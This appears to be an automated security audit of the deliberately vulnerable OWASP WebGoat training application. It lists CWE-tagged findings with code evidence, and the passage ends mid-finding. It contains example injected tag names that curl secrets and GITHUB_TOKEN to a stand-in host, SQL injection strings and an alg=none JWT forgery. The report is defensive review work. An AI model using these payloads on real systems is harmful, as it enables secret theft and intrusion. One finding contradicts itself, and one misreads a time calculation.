
## .github/workflows/build.yml

### [MEDIUM] Missing explicit `permissions` for GITHUB_TOKEN
- **File**: `.github/workflows/build.yml:13`
- **CWE**: CWE-732
- **Evidence**:
```
jobs:
    pre-commit:
        name: Pre-commit check
        runs-on: ubuntu-latest
```
- **Explanation**: The workflow never declares a `permissions` block, so the `GITHUB_TOKEN` inherits the repository/organization default, which is often permissive (read/write). A compromised or malicious step (e.g., a third-party action or a dependency in a pull request) can then read or modify repository contents, releases, or other protected resources. Adding `permissions: contents: read` at the workflow or job level would constrain the token.

### [MEDIUM] Checkout persists credentials by default
- **File**: `.github/workflows/build.yml:19`
- **CWE**: CWE-522
- **Evidence**:
```
-   name: Checkout git repository
    uses: actions/checkout@v7
```
- **Explanation**: `actions/checkout` stores the `GITHUB_TOKEN` in the git config by default (`persist-credentials: true`). Any subsequent step — including third-party actions or build scripts running untrusted pull-request code — can read the token from `.git/config` or the environment and use it to access the repository or other resources. Setting `persist-credentials: false` (or using a read-only token) removes this exposure.

### [MEDIUM] Third-party actions pinned by mutable tag instead of commit SHA
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: Actions are referenced by mutable version tags (`@v3.0.1`, `@v1.2.0`, and likewise `actions/checkout@v7` / `actions/setup-python@v7`). A tag can be re-pointed by the action maintainer or an attacker who compromises the action's repository, causing arbitrary code to run in the build with the workflow's token and environment. Pinning to a full commit SHA (with a comment noting the version) prevents this supply-chain substitution.

### [LOW] `pull_request` trigger runs untrusted code with repository context
- **File**: `.github/workflows/build.yml:3`
- **CWE**: CWE-94
- **Evidence**:
```
on:
    pull_request:
        paths-ignore:
            - '.txt'
            - 'LICENSE'
            - 'docs/**'
        branches: [ main ]
```
- **Explanation**: The workflow executes on `pull_request` events, which run code from the contributor's branch (via `mvn verify` and pre-commit hooks). Combined with the missing `permissions` restriction and credential persistence noted above, a malicious pull request can exfiltrate the token or repository data. Using `pull_request_target` is not present (good), but the workflow should still be hardened with read-only permissions, `persist-credentials: false`, and SHA-pinned actions.

## .github/workflows/release.yml

### [HIGH] Shell command injection via attacker-controlled tag name in release workflow
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
- name: "Set labels for ${{ github.ref }}"
  run: |
    echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
    WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
    echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
and later:
```
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: `github.ref_name` is the tag name, which is attacker-controlled input (any user with push access can create a tag; git ref names allow `$`, `(`, `)`, `;`, `&`, backticks, etc.). The expression is interpolated directly into the `run:` script text, so a tag such as `v$(curl evil.example/$(env))` or `v;curl evil.example/$GITHUB_TOKEN;#` executes arbitrary shell in the release job. That job holds `contents: write`, `GITHUB_TOKEN`, and (in the same job) Docker Hub credentials (`DOCKERHUB_USERNAME`/`DOCKERHUB_TOKEN`), and pushes a public release and Docker images — so the attacker can exfiltrate secrets, tamper with the release artifacts, or push malicious images to `webgoat/webgoat`. The same pattern repeats at lines 30, 42, 68, 71, 81, 84 (via `env.WEBGOAT_MAVEN_VERSION`) and 117/124 (via `github.ref_name` in action inputs).

### [MEDIUM] Third-party actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
- uses: softprops/action-gh-release@v3
...
- uses: devops-infra/action-commit-push@v1.5.0
...
- uses: devops-infra/action-pull-request@v1.4.0
...
- uses: docker/login-action@v4.7.0
- uses: docker/build-push-action@v7.3.0
```
- **Explanation**: Actions are referenced by mutable version tags (`@v3`, `@v1.5.0`, `@v4.7.0`, `@v7.3.0`) rather than immutable commit SHAs. A compromised or re-tagged upstream action (or a malicious maintainer) can silently change the code that runs with `contents: write`, `pull-requests: write`, `GITHUB_TOKEN`, and Docker Hub credentials, enabling release tampering and secret theft. Pinning to full-length commit SHAs (with a comment noting the version) would mitigate this.

## Dockerfile

_No vulnerabilities found._

## pom.xml

_No vulnerabilities found._

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [CRITICAL] Insecure deserialization triggering arbitrary command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:67`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-78 (OS Command Injection)
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: `readObject` is invoked automatically by `ObjectInputStream` when an attacker-supplied serialized `VulnerableTaskHolder` is deserialized. The attacker controls `taskAction`, and the object executes it via `Runtime.exec()` during deserialization — before any application-level validation or authorization can occur. The guard (`startsWith("sleep") || startsWith("ping")` and `length() < 22`) is a weak, bypassable filter: any string beginning with `sleep` or `ping` under 22 characters is executed (e.g. `ping -c 1 <host>`, `sleep 5`), and the check does not prevent the deserialization-driven execution path itself. If this class is reachable from any untrusted deserialization endpoint (e.g., a session/cache/queue of serialized objects), an attacker can cause arbitrary command execution / outbound network requests (SSRF) in the context of the application process.

### [HIGH] Deserialization-time side effects bypass application controls
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
```
- **Explanation**: The `readObject` method performs privileged actions (process execution, network-adjacent commands) as part of deserialization, with no authentication, integrity check, or allowlist enforced on the serialized payload. Any code path that deserializes attacker-controlled bytes into this class (or a subclass) executes attacker-chosen commands automatically, with no chance for the caller to reject the object before side effects occur. This is the root cause of the command-execution risk above and should be eliminated by removing command execution from the deserialization path entirely.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] CSRF protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF protection removes the anti-forgery token check for all state-changing requests. An attacker can craft cross-site requests (e.g., forms or auto-submitting pages) that ride the victim's authenticated session to perform actions such as changing data, posting mail, or invoking other authenticated endpoints.

### [HIGH] Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's default headers removes protections such as X-Content-Type-Options, X-Frame-Options/frame-ancestors, Referrer-Policy, and HSTS-related headers. This leaves the application exposed to clickjacking, MIME-sniffing, and other header-dependent attacks.

### [HIGH] Plaintext password encoder (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: Passwords are stored and compared in plaintext. Anyone with access to the user store (database, logs, backups) can read all credentials, and any credential leakage exposes every user's password directly.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
"/actuator/**")
    .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints (health, metrics, env, beans, mappings, etc.) are reachable without authentication. Depending on exposure, this can leak application configuration, environment variables, internal routes, and other sensitive runtime details to any unauthenticated user.

### [MEDIUM] Unauthenticated POST to /mail endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-284
- **Evidence**:
```
.requestMatchers(HttpMethod.POST, "/mail")
.permitAll()
```
- **Explanation**: Any unauthenticated client can POST to /mail, allowing arbitrary mail delivery/injection into the mailbox without a session. This can be abused for spam, mailbox pollution, or triggering mail-related processing logic.

### [LOW] Logout does not fully invalidate session state
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:70`
- **CWE**: CWE-384
- **Evidence**:
```
.logout(logout -> logout.deleteCookies("JSESSIONID").invalidateHttpSession(true))
```
- **Explanation**: The logout handler deletes the JSESSIONID cookie and invalidates the session, but does not clear the authentication context/remember-me tokens or other cookies, so residual authentication state may persist in some flows. (Note: this is a minor hardening gap rather than a standalone exploit.)

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Unauthenticated mass-delete of all mailbox contents
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The `DELETE /mail` endpoint performs `mailboxRepository.deleteAll()` with no authentication or authorization check and no scoping to the caller's mailbox. Any unauthenticated or low-privilege caller can wipe every user's mailbox, destroying data and causing denial of service for all users.

### [HIGH] Unauthenticated arbitrary email creation / mass assignment
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862 (Missing Authorization) / CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint accepts a fully client-controlled `Email` object (recipient, sender, subject, body, read flag, etc.) with no authentication, no validation, and no restriction that the recipient be the caller. An attacker can inject arbitrary emails into any user's mailbox (e.g., spoofed messages impersonating other users), spam or poison mailboxes, and persist attacker-controlled content that is later rendered in the mailbox view.

### [MEDIUM] Anonymous fallback and unscoped mailbox access
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:36`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
      String username = (null != authentication) ? authentication.getName() : "anonymous";
      ModelAndView modelAndView = new ModelAndView();
      List<Email> emails = mailboxRepository.findByRecipientOrderByTimeDesc(username);
```
- **Explanation**: When no authentication is present, the controller falls back to the literal recipient `"anonymous"` rather than rejecting the request. Any unauthenticated caller can read and mark-as-read the shared `"anonymous"` mailbox (and the `/mail/count` endpoint similarly exposes its unread count), and the read-marking side effect (`email.setRead(true)` + `saveAll`) lets an unauthenticated caller mutate mailbox state.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL injection via unsanitized username in CREATE SCHEMA statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
private void createLessonsForUser(WebGoatUser webGoatUser) {
  jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
  flywayLessons.apply(webGoatUser.getUsername()).migrate();
}
```
- **Explanation**: The username is concatenated directly into a raw SQL statement. Since `addUser(username, password)` accepts a caller-supplied username and passes it to `createLessonsForUser`, an attacker who can register/create a user (or trigger this path) can supply a username containing a double-quote and arbitrary SQL (e.g. `x"; DROP SCHEMA ...; --`), breaking out of the quoted identifier and executing additional statements through `jdbcTemplate.execute`. This can lead to unauthorized schema creation/deletion or other database-level actions, and the same unsanitized username is then used to derive the Flyway schema name. The username should be validated against a strict allowlist (e.g. `[A-Za-z0-9_]+`) or the schema name should be parameterized/validated before use.

Note: the plaintext password storage (`NoOpPasswordEncoder`) is an intentional design choice of this intentionally-vulnerable training application, so it is not reported as a defect here.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass via missing-parameter logic in verifyAccount
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
```
- **Explanation**: The checks only reject a submitted answer when the key is present and wrong. If a key is absent, the check is skipped entirely. An attacker can submit a map with the correct size (2 entries) that omits `secQuestion1` and substitutes an arbitrary key (e.g. `{"secQuestion0": "Dr. Watson", "secQuestion2": "x"}`). Size matches, `secQuestion0` is correct, `secQuestion1` is absent so its check is skipped, and the method returns `true` — bypassing account verification.

### [MEDIUM] Verification ignores the userId parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-863
- **Evidence**:
```
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
```
- **Explanation**: The `userId` argument is never used; every verification is performed against the hardcoded `verifyUserId` (1223445). Any user's submitted answers are validated against the same fixed credential set, so verification does not actually bind the result to the claimed account.

Note: this file is part of OWASP WebGoat, a deliberately vulnerable training application, so these flaws are intentional teaching material rather than defects in production code.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [SEVERITY] HIGH SQL injection via string concatenation in login query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: The `password_login` request parameter is concatenated directly into the SQL string (and `username_login` is concatenated too, though it is constrained to "Larry"). An attacker can supply a crafted password such as `' OR '1'='1` to alter the query logic, bypassing the intended credential check and returning a matching row, which yields the challenge flag. The `PreparedStatement` is used only as a wrapper; no bind parameters are used, so the injection is fully exploitable. (Note: this is the intentionally vulnerable WebGoat training challenge, but the flaw is real and exploitable as written.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] RSA generated with small/weak public exponent (Fermat primes)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-327
- **Evidence**:
```
      RSAKeyGenParameterSpec kpgSpec =
          new RSAKeyGenParameterSpec(
              2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: The public exponent is randomly chosen from {3, 5, 17, 257, 65537}. Exponents of 3, 5, 17, and 257 are far below the conventional minimum (e.g., 65537). With a small public exponent, RSA is vulnerable to low-exponent attacks (e.g., Hastad's broadcast/common-modulus attacks and small-message recovery), and signatures/keys generated this way are not reliably secure. Because the choice is random, a fraction of generated key pairs (e.g., exponent 3) are weak, undermining the integrity/confidentiality guarantees the lesson and any caller rely on.

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

Note: this file is part of OWASP WebGoat, a deliberately vulnerable training application, so the weaknesses below are the intended lesson content rather than accidental defects. They are still concrete, exploitable weaknesses in the code as written.

### [MEDIUM] Use of MD5 for hashing secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-328
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
```
- **Explanation**: MD5 is cryptographically broken and unsalted; an attacker who obtains the hash can trivially reverse it via rainbow tables/brute force against the small fixed secret list (`SECRETS`), recovering the secret.

### [LOW] Insecure pseudo-random number generator for secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is a predictable PRNG; an attacker who can observe enough outputs (or the session-stored hash) can predict which secret was chosen, defeating the purpose of the exercise.

### [LOW] Secrets stored in session attributes
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:44`
- **CWE**: CWE-200
- **Evidence**:
```
request.getSession().setAttribute("md5Secret", secret);
```
- **Explanation**: Plaintext secrets are kept in the server-side session for the lifetime of the session, increasing exposure if the session store is compromised or the session is reused.

Also observed (not a security issue, but a functional bug): `getSha256` reads the session attribute `"sha256"` (line 53) but stores it under `"sha256Hash"` (line 57), so the cached value is never reused.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

### [HIGH] Private key exposed over HTTP endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:49`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
  String privateKey = (String) request.getSession().getAttribute("privateKeyString");
  if (privateKey == null) {
    KeyPair keyPair = CryptoUtil.generateKeyPair();
    privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
    request.getSession().setAttribute("privateKeyString", privateKey);
    request.getSession().setAttribute("keyPair", keyPair);
  }
  return privateKey;
```
- **Explanation**: The `/crypto/signing/getprivate` endpoint returns the PEM-encoded RSA private key to any caller holding a session. Anyone who can obtain a session (or otherwise reach the endpoint) can retrieve the private key and forge signatures for that key pair. Note: this is the intended behavior of the WebGoat cryptography lesson (it exists to teach signing/verification weaknesses), but as written it is a genuine private-key exposure and must never be deployed outside the training environment.

_No other concrete vulnerabilities found._ (The `verify` endpoint has a null-deref risk if `keyPair` is absent from the session, but that is a robustness issue, not a security flaw.)

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:43`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is base64-decoded and passed directly to `ObjectInputStream.readObject()` with no allowlist, filter, or type restriction. An attacker can supply a serialized payload that triggers arbitrary deserialization (e.g., gadget chains), leading to remote code execution or other impact. Note: this is the intentional, documented behavior of the OWASP WebGoat training lesson (the task is designed to demonstrate insecure deserialization), so it is not a defect to "fix" in the training context — but as a code pattern it is a genuine, exploitable CWE-502 weakness and must never be used in a production application.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session ID generation
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:29`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-338 (Use of Cryptographically Weak PRNG)
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are built from a single incrementing counter (`++id`) plus a millisecond timestamp, seeded from `java.util.Random`. An attacker who observes one session ID (or can guess the counter range) can enumerate subsequent IDs and forge an `Authentication` with a valid session ID. Combined with the check at lines 40-44 (`sessions.contains(authentication.getId())` → `setAuthenticated(true)`), this allows an attacker to authenticate as a previously authorized user without credentials — session hijacking/fixation.

### [MEDIUM] Session fixation / missing session invalidation on authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40`
- **CWE**: CWE-384 (Session Fixation)
- **Evidence**:
```
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: A client-supplied session ID is accepted as authenticated if it appears in the server-side session queue, with no rotation or re-issuance of the session ID after authentication. An attacker who obtains or predicts a valid session ID can present it and be treated as authenticated, bypassing the login flow.

Note: this file is part of WebGoat, an intentionally vulnerable training application (the comment `// weak id value and mechanism` and the `hijacksession` lesson name confirm the weakness is deliberate). The findings above describe the intentional lesson weaknesses, not a production defect.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — unauthorized profile modification by path-supplied userId
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:51`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
```
- **Explanation**: The endpoint takes `userId` from the URL path and uses it directly to construct the profile being modified, but never verifies that `userId` matches the authenticated user (`authUserId`). The only check compares the *request body's* `userId` field against `authUserId`, not the path variable. An attacker can therefore send a PUT to `/IDOR/profile/<victim-user-id>` with a body containing a different `userId`, and the server will apply the attacker-supplied `color` and `role` to the victim's profile (and persist it in the session). This is a classic broken-access-control/IDOR flaw allowing an authenticated user to modify another user's profile data. Note: this file is part of WebGoat, a deliberately vulnerable training application, so the flaw is intentional and documented in the code comments; it should not be treated as a defect in a production deployment.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) — no horizontal access control on profile lookup
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:49`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
if (userId != null && !userId.equals(authUserId)) {
  // on the right track
  UserProfile requestedProfile = new UserProfile(userId);
  // secure code would ensure there was a horizontal access control check prior to dishing up
  // the requested profile
  if (requestedProfile.getUserId() != null
      && requestedProfile.getUserId().equals("2342388")) {
```
- **Explanation**: The endpoint takes an arbitrary `userId` path variable and returns that user's profile without verifying that the authenticated session user is authorized to view it. Any authenticated user (e.g., "tom") can request `/IDOR/profile/<other-user-id>` and receive another user's profile data. Note: this is the intentional, documented flaw of the WebGoat IDOR lesson (the code comments and `AssignmentHints` confirm it is a deliberate training target), so it is not a defect to fix in the training application itself — but as a plain code review it is a genuine, exploitable horizontal-access-control bypass. In any non-training deployment, the fix is to enforce a server-side authorization check (e.g., compare the requested `userId` against the authenticated user's identity or an explicit permission) before returning the profile.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded credentials and JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The login password and the HS512 signing key are committed in source. Anyone with access to the repository (or the deployed artifact) can authenticate as Jerry and forge/sign arbitrary JWTs, defeating the entire token-based access control in this endpoint.

### [HIGH] Expired JWT accepted for token refresh
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:124`
- **CWE**: CWE-613
- **Evidence**:
```
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }
```
- **Explanation**: When the access token is expired, the endpoint still extracts the `user` claim from the expired token and, if a valid refresh token is supplied, issues a brand-new access token via `createNewTokens(user)`. Expiry is effectively bypassed: an attacker holding an expired token (and a valid refresh token) can mint fresh tokens indefinitely, defeating the token's lifetime.

### [HIGH] Unsigned (alg=none) JWT accepted by the parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91`
- **CWE**: CWE-347
- **Evidence**:
```
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        ...
        if ("Tom".equals(user)) {
          if ("none".equals(jwt.getHeader().get("alg"))) {
```
- **Explanation**: The parser is configured with a signing key but the code explicitly handles and rewards tokens whose header `alg` is `none`. An attacker can craft an unsigned JWT with `alg: none` and a `user: Tom` claim; the parser accepts it and the endpoint returns a success result, granting the protected action without any valid signature.

### [MEDIUM] Access token issued with a future `iat`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:71`
- **CWE**: CWE-613
- **Evidence**:
```
              .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: The token's `iat` is set 10 days in the future, so the token is not valid at issuance and the intended validity window is misrepresented; combined with the refresh flow this weakens the token's temporal guarantees and can be used to bypass expiry-based checks.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

Note: this file is part of WebGoat, an intentionally vulnerable training application, so the weaknesses below are deliberate lesson material rather than defects in a production system. They are still concrete, exploitable weaknesses present in the code as written.

### [MEDIUM] Hardcoded JWT signing secrets in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
```
- **Explanation**: The signing secrets are hardcoded in the source tree and shipped with the application. Anyone with access to the source (or the deployed artifact) can read the secret list, brute-force the five candidates, and forge valid HS256 tokens for any claims (e.g., `username=WebGoat`), bypassing the `/JWT/secret` check entirely.

### [LOW] Weak pseudo-random selection of the signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:37`
- **CWE**: CWE-338
- **Evidence**:
```
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: `java.util.Random` is a predictable PRNG, and the secret is drawn from a tiny 5-value set. An attacker who can observe or predict the PRNG state (or simply try all five candidates) can determine the active secret and forge tokens.

### [LOW] Claim validation checks presence only, not values
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:65`
- **CWE**: CWE-345
- **Evidence**:
```
        if (!claims.keySet().containsAll(expectedClaims)) {
```
- **Explanation**: The endpoint only verifies that the expected claim names exist; it never validates claim values (e.g., `iss`, `aud`, `exp`, `sub`). A forged token with the right claim names but arbitrary values is accepted as long as the signature verifies, which is the intended lesson behavior but is a real weakness in any non-training context.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] Hardcoded JWT signing secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is a hardcoded, publicly visible constant (`"victory"`). Anyone with access to the source (or the deployed artifact) can forge validly-signed JWTs, including tokens with `admin=true`, bypassing the admin-only `resetVotes` endpoint and the user-validation logic in `getVotes`/`vote`.

### [HIGH] Substring-based user validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-863
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a plain string `"TomJerrySylvester"`, and `String.contains` performs substring matching. Any substring of that string (e.g. `"Tom"`, `"Jerry"`, `"T"`) is treated as a valid user, so an attacker can log in as a "valid" user without being one. The same flawed check is repeated at lines 144 and 180.

### [MEDIUM] JWT issued in the future with no expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112`
- **CWE**: CWE-613
- **Evidence**:
```
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The token is issued with an `iat` 10 days in the future and no `exp` claim is set. Tokens never expire, so a stolen or forged token remains valid indefinitely; the future `iat` also indicates the token is not properly time-bounded.

### [LOW] Session cookie set without security flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-614
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created with no `HttpOnly`, `Secure`, or `SameSite` attributes. It is readable from JavaScript (XSS can exfiltrate it) and is sent over plain HTTP and cross-site requests, increasing exposure of the bearer token.

### [LOW] Unhandled ClassCastException on malformed `user` claim
